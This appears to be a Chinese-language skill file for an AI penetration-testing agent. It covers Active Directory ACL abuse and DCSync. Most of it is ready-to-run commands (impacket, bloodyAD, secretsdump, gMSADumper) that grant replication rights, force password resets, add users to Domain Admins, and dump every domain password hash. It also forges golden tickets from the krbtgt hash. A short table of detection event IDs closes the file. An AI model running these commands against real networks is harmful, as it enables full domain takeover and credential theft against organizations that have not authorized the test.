---
name: ad-acl
description: 【域渗透】ACL 滥用与 DCSync：GenericAll/WriteDACL/GenericWrite/ReadGMSAPassword、强制改密码、DCSync 拿域管哈希
whenToUse: BloodHound 报出 ACL 攻击路径（GenericAll/WriteDACL 等）或要 DCSync 时
role: exec
category: AD
tags: [ad, acl, dcsync, genericall, writedacl, gmsa]
enabled: true
---

# ACL 滥用与 DCSync

域对象 ACL 配错 = 授权「能改谁」而不是「能登谁」。BloodHound 的 ACL 边比密码更值钱。

## 1. 看路径（BloodHound）

- `Shortest Paths from Owned to Domain Admins`，点开每条边看权限类型。
- 常见边：`GenericAll`、`WriteDACL`、`WriteOwner`、`GenericWrite`、`ForceChangePassword`、`ReadGMSAPassword`、`AddMember`、`AllowedToDelegate`。

## 2. 各权限打法

### GenericAll / WriteDACL（对象上）

能改目标对象的 DACL → 给自己加权限：

```bash
# 给自己加 DCSync（目标必须是域对象）
impacket-dacledit -action write -rights DCSync -principal <our_user> -target-dn 'DC=<domain>,DC=<local>' <domain>/<user>:<pass>
# 或给某账号加 GenericAll
bloodyAD --host <dc_ip> -d <domain> -u <user> -p <pass> add genericAll '<target>' '<our_user>'
```

### ForceChangePassword

```bash
bloodyAD --host <dc_ip> -d <domain> -u <user> -p <pass> set password '<target>' 'NewPass123!'
# 或
net user <target> NewPass123! /domain   # 有权限时
```

改完用新密码登录目标（记 `credential_add`）。

### GenericWrite（目标属性）

- 改 `msDS-AllowedToActOnBehalfOfOtherIdentity` → RBCD（见 ad-kerberos）。
- 改用户 `servicePrincipalName` → 目标 Kerberoast。
- 改 `scriptPath` / `logonWorkstation`（配合登录触发）。

```bash
bloodyAD --host <dc_ip> -d <domain> -u <user> -p <pass> set object '<target>' msDS-AllowedToActOnBehalfOfOtherIdentity -v '<fake_machine_sid>'
```

### ReadGMSAPassword

```bash
# 直接读 GMSA 密码（明文，Net-NTLM 计算而来）
python3 -m pip install gmsadumper
gMSADumper.py -u <user> -p <pass> -d <domain> -l <dc_ip>
# 或 bloodyAD
bloodyAD --host <dc_ip> -d <domain> -u <user> -p <pass> get object '<gmsa>$' --attr msDS-ManagedPassword
```

GMSA 密码是 256 字符随机，但可直接用（记 `credential_add` secret_type=gmsa）。

### AddMember（能往组里加人）

```bash
bloodyAD --host <dc_ip> -d <domain> -u <user> -p <pass> add groupMember 'Domain Admins' '<our_user>'
net group "Domain Admins" <our_user> /add /domain   # 有权限时
```

### AllowedToDelegate（强制/约束委派）

见 ad-kerberos 第 3 节。

## 3. DCSync（拿到域管前的最后一击，也是目标）

```bash
# 有 DCSync 权限后直接 dump 全域哈希
secretsdump.py <domain>/<user>:<pass>@<dc_ip> -just-dc-ntlm -outputfile dcsync.out
# 或
secretsdump.py -hashes :<hash> <domain>/<user>@<dc_ip> -just-dc
```

- 目标：`krbtgt` 哈希（黄金票据）、`Administrator` 哈希（Pass-the-Hash 登录 DC）。
- **krbtgt 哈希 = 黄金票据原料**：
  ```bash
  # 黄金票据（不落盘，内存执行）
  impacket-ticketer -nthash <krbtgt_hash> -domain-sid <sid> -domain <domain> administrator
  export KRB5CCNAME=administrator.ccache
  secretsdump.py -k -no-pass -just-dc <dc_ip>
  ```

## 4. 记账

- 每改一次 ACL / 密码 / 组成员：`chain_add` 记操作 + 目标 + 结果。
- 拿到的哈希/密码/票据：`credential_add`（secret_type=nthash/gmsa/kerberos_ticket）。
- krbtgt 哈希拿到后标注 `severity=critical`。

## 5. 检测对照

| 操作 | 关键 Event | 备注 |
| --- | --- | --- |
| DCSync | 4662（DS-Replication-Get-Changes） | 非 DC 账号执行就是告警 |
| 改 ACL | 5136（目录服务更改） | 看 attribute 与 object |
| 改密码 | 4724 | 高权限账号被改最可疑 |
| GMSA 读 | 4662 | 同上 |
